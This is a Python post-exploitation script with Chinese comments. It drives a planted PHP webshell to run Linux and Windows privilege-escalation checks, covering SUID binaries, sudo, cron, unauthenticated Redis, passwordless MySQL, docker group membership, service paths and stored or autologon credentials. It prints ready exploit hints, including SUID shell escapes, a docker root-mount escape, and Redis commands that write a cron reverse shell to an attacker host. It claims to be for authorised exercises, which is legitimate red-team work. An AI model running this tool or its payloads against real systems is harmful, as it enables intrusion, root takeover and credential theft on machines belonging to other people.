#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
权限提升检查脚本（通过 WebShell 执行）

用途：
    在已获得 WebShell 的基础上，检查可用的权限提升路径。
    仅用于已授权的攻防演练。

使用方法：
    python privesc_checker.py --webshell-url https://target/shell.php --webshell-password cmd --os linux
    python privesc_checker.py --webshell-url https://target/shell.php --webshell-password cmd --os windows

输出：
    - 控制台：实时显示检查结果
    - JSON 文件：完整提权检查报告
"""
import argparse
import json
import ssl
import time
import urllib.request
import urllib.parse
import urllib.error
from datetime import datetime
import base64


def exec_via_webshell(url, password, cmd, timeout=30):
    """通过 WebShell 执行命令"""
    cmd_b64 = base64.b64encode(cmd.encode('utf-8')).decode('ascii')
    php_code = f'system(base64_decode("{cmd_b64}"));'
    payload = urllib.parse.urlencode({password: php_code})

    headers = {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:149.0) Gecko/20100101 Firefox/149.0',
        'Content-Type': 'application/x-www-form-urlencoded',
    }

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE

    req = urllib.request.Request(url, data=payload.encode('utf-8'), method='POST', headers=headers)
    t0 = time.time()
    try:
        resp = urllib.request.urlopen(req, context=ctx, timeout=timeout)
        raw = resp.read().decode('utf-8', errors='replace')
        elapsed = time.time() - t0
        return True, raw, elapsed
    except urllib.error.HTTPError as e:
        raw = e.read().decode('utf-8', errors='replace') if e.fp else ''
        elapsed = time.time() - t0
        return False, raw, elapsed
    except Exception as e:
        elapsed = time.time() - t0
        return False, str(e), elapsed


# Linux 提权检查项
LINUX_CHECKS = {
    'current_privileges': {
        'cmd': 'id; whoami',
        'desc': '当前权限',
        'risk': 'info',
    },
    'os_version': {
        'cmd': 'cat /etc/os-release 2>/dev/null || cat /etc/redhat-release 2>/dev/null',
        'desc': '操作系统版本（查询潜在内核提权）',
        'risk': 'info',
    },
    'kernel_version': {
        'cmd': 'uname -r',
        'desc': '内核版本（查询潜在内核提权）',
        'risk': 'info',
    },
    'suid_files': {
        'cmd': 'find / -perm -4000 -type f 2>/dev/null',
        'desc': 'SUID 文件（常见提权路径）',
        'risk': 'high',
        'exploit_hints': [
            'bash -p → 直接获得 euid=0',
            'find -exec → find . -exec /bin/sh \\;',
            'nmap --interactive → !sh',
            'python -c "import os; os.setuid(0); os.system(\'/bin/sh\')"',
            'perl -e \'use POSIX(setuid); setuid(0); exec "/bin/sh"\'',
        ],
    },
    'sudo_permissions': {
        'cmd': 'sudo -l 2>/dev/null',
        'desc': 'sudo 权限（GTFOBins 查询可利用命令）',
        'risk': 'high',
        'exploit_hints': ['查询 https://gtfobins.github.io/ 对应命令'],
    },
    'writable_cron': {
        'cmd': 'ls -la /etc/cron.d/ /etc/cron.daily/ /etc/cron.hourly/ /var/spool/cron/ 2>/dev/null',
        'desc': '可写 cron 目录（写入计划任务提权）',
        'risk': 'high',
    },
    'cron_content': {
        'cmd': 'cat /etc/crontab 2>/dev/null; for f in /etc/cron.d/*; do echo "=== $f ==="; cat "$f" 2>/dev/null; done',
        'desc': 'cron 任务内容（检查可利用任务）',
        'risk': 'medium',
    },
    'redis_unauth': {
        'cmd': 'redis-cli -h 127.0.0.1 ping 2>/dev/null',
        'desc': 'Redis 未授权访问（写 cron/SSH key/计划任务提权）',
        'risk': 'critical',
        'exploit_hints': [
            'redis-cli -h 127.0.0.1 flushall',
            'redis-cli -h 127.0.0.1 set xx "\\n* * * * * root bash -c \'bash -i >& /dev/tcp/attacker/4444 0>&1\'\\n"',
            'redis-cli -h 127.0.0.1 config set dir /etc/cron.d',
            'redis-cli -h 127.0.0.1 config set dbfilename rootshell',
            'redis-cli -h 127.0.0.1 save',
        ],
    },
    'mysql_root': {
        'cmd': 'mysql -u root -e "SELECT 1" 2>/dev/null && echo "MYSQL_ROOT_OK"',
        'desc': 'MySQL root 无密码（UDF 提权）',
        'risk': 'critical',
    },
    'docker_group': {
        'cmd': 'id | grep docker',
        'desc': 'docker 组成员（挂载根目录提权）',
        'risk': 'critical',
        'exploit_hints': ['docker run -v /:/mnt -it alpine chroot /mnt sh'],
    },
    'writable_etc': {
        'cmd': 'find /etc -writable -type f 2>/dev/null | head -20',
        'desc': '/etc 可写文件（修改 passwd/shadow 提权）',
        'risk': 'critical',
    },
    'writable_opt': {
        'cmd': 'find /opt /usr/local -writable -type f 2>/dev/null | head -20',
        'desc': '/opt /usr/local 可写文件（替换二进制提权）',
        'risk': 'medium',
    },
    'installed_tools': {
        'cmd': 'which nmap python python3 perl ruby gcc curl wget nc ncat redis-cli mysql psql docker 2>/dev/null',
        'desc': '已安装工具（辅助提权）',
        'risk': 'info',
    },
    'capabilities': {
        'cmd': 'getcap -r / 2>/dev/null | head -20',
        'desc': '文件 capabilities（cap_setuid 可提权）',
        'risk': 'high',
    },
    'path_writable': {
        'cmd': 'for d in $(echo $PATH | tr ":" "\\n"); do ls -ld "$d" 2>/dev/null | grep "^d.*\\(www\\|users\\|others\\)"; done',
        'desc': 'PATH 可写目录（劫持命令提权）',
        'risk': 'medium',
    },
}

# Windows 提权检查项
WINDOWS_CHECKS = {
    'current_privileges': {
        'cmd': 'whoami /all',
        'desc': '当前权限与特权',
        'risk': 'info',
    },
    'system_info': {
        'cmd': 'systeminfo',
        'desc': '系统信息（补丁缺失检查）',
        'risk': 'info',
    },
    'always_install_elevated': {
        'cmd': 'reg query HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated 2>nul & reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated 2>nul',
        'desc': 'AlwaysInstallElevated（msiexec 提权）',
        'risk': 'critical',
    },
    'unquoted_service_paths': {
        'cmd': 'wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\\windows"',
        'desc': '未引用服务路径（写入恶意 exe）',
        'risk': 'high',
    },
    'writable_service_dirs': {
        'cmd': 'accesschk.exe -uwcqv "Authenticated Users" * 2>nul',
        'desc': '可写服务目录（修改服务提权）',
        'risk': 'high',
    },
    'scheduled_tasks': {
        'cmd': 'schtasks /query /fo LIST /v | findstr /i "TaskName Run As User"',
        'desc': '计划任务（检查高权限任务）',
        'risk': 'medium',
    },
    'stored_credentials': {
        'cmd': 'cmdkey /list',
        'desc': '存储的凭据（runas /savecred）',
        'risk': 'high',
    },
    'registry_autologon': {
        'cmd': 'reg query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon" 2>nul | findstr /i "DefaultUserName DefaultPassword"',
        'desc': '注册表自动登录凭据',
        'risk': 'high',
    },
}


def run_checks(url, password, os_type):
    """执行提权检查"""
    checks = LINUX_CHECKS if os_type == 'linux' else WINDOWS_CHECKS
    results = []

    print(f'[*] 执行 {os_type} 提权检查（{len(checks)} 项）')
    print()

    for name, check in checks.items():
        cmd = check['cmd']
        desc = check.get('desc', '')
        risk = check.get('risk', 'info')

        print(f'[{risk.upper():8s}] {name}: {desc}')
        ok, output, elapsed = exec_via_webshell(url, password, cmd, timeout=60)

        # 判断是否发现可利用项
        is_vulnerable = False
        if ok and output.strip():
            if name == 'suid_files' and ('bash' in output or 'nmap' in output or 'find' in output):
                is_vulnerable = True
            elif name == 'sudo_permissions' and 'NOPASSWD' in output:
                is_vulnerable = True
            elif name == 'redis_unauth' and 'PONG' in output:
                is_vulnerable = True
            elif name == 'mysql_root' and 'MYSQL_ROOT_OK' in output:
                is_vulnerable = True
            elif name == 'docker_group' and 'docker' in output:
                is_vulnerable = True
            elif name == 'writable_etc' and output.strip():
                is_vulnerable = True
            elif name == 'always_install_elevated' and '0x1' in output:
                is_vulnerable = True
            elif name == 'unquoted_service_paths' and output.strip():
                is_vulnerable = True
            elif name == 'stored_credentials' and output.strip():
                is_vulnerable = True

        status = '🚨 VULN' if is_vulnerable else ('✓ OK' if ok else '✗ FAIL')
        print(f'  → {status} ({len(output)} bytes, {elapsed:.1f}s)')
        if is_vulnerable:
            print(f'  → 输出: {output[:300]}')
            if 'exploit_hints' in check:
                print(f'  → 利用提示:')
                for hint in check['exploit_hints']:
                    print(f'      {hint}')
        print()

        results.append({
            'name': name,
            'desc': desc,
            'risk': risk,
            'cmd': cmd,
            'output': output[:2000] if output else '',
            'vulnerable': is_vulnerable,
            'elapsed': round(elapsed, 3),
            'exploit_hints': check.get('exploit_hints', []),
        })

    return results


def main():
    parser = argparse.ArgumentParser(description='权限提升检查脚本（通过 WebShell 执行）')
    parser.add_argument('--webshell-url', required=True, help='WebShell URL')
    parser.add_argument('--webshell-password', required=True, help='WebShell 密码')
    parser.add_argument('--os', required=True, choices=['linux', 'windows'], help='目标操作系统')
    parser.add_argument('--output', default='privesc_report.json', help='输出 JSON 文件')
    args = parser.parse_args()

    print('=' * 70)
    print('权限提升检查脚本')
    print('=' * 70)
    print(f'WebShell: {args.webshell_url}')
    print(f'OS: {args.os}')
    print('=' * 70)
    print()

    # 验证 WebShell 连通性
    print('[*] 验证 WebShell 连通性...')
    test_cmd = 'id' if args.os == 'linux' else 'whoami'
    ok, output, _ = exec_via_webshell(args.webshell_url, args.webshell_password, test_cmd)
    if not ok:
        print(f'[!] WebShell 连接失败: {output[:200]}')
        return
    print(f'[+] WebShell 连接成功: {output.strip()}')
    print()

    # 执行检查
    results = run_checks(args.webshell_url, args.webshell_password, args.os)

    # 统计
    vuln_count = sum(1 for r in results if r['vulnerable'])
    print('=' * 70)
    print(f'检查完成: {len(results)} 项, 发现可利用项: {vuln_count} 项')
    print('=' * 70)

    if vuln_count > 0:
        print('\n🚨 可利用提权路径:')
        for r in results:
            if r['vulnerable']:
                print(f'  [{r["risk"].upper()}] {r["name"]}: {r["desc"]}')
                if r['exploit_hints']:
                    for hint in r['exploit_hints']:
                        print(f'    → {hint}')

    # 保存报告
    report = {
        'target': args.webshell_url,
        'os': args.os,
        'timestamp': datetime.now().isoformat(),
        'summary': {
            'total_checks': len(results),
            'vulnerable': vuln_count,
            'safe': len(results) - vuln_count,
        },
        'vulnerable_paths': [r for r in results if r['vulnerable']],
        'all_results': results,
    }

    with open(args.output, 'w', encoding='utf-8') as f:
        json.dump(report, f, ensure_ascii=False, indent=2)

    print(f'\n报告已保存到: {args.output}')


if __name__ == '__main__':
    main()
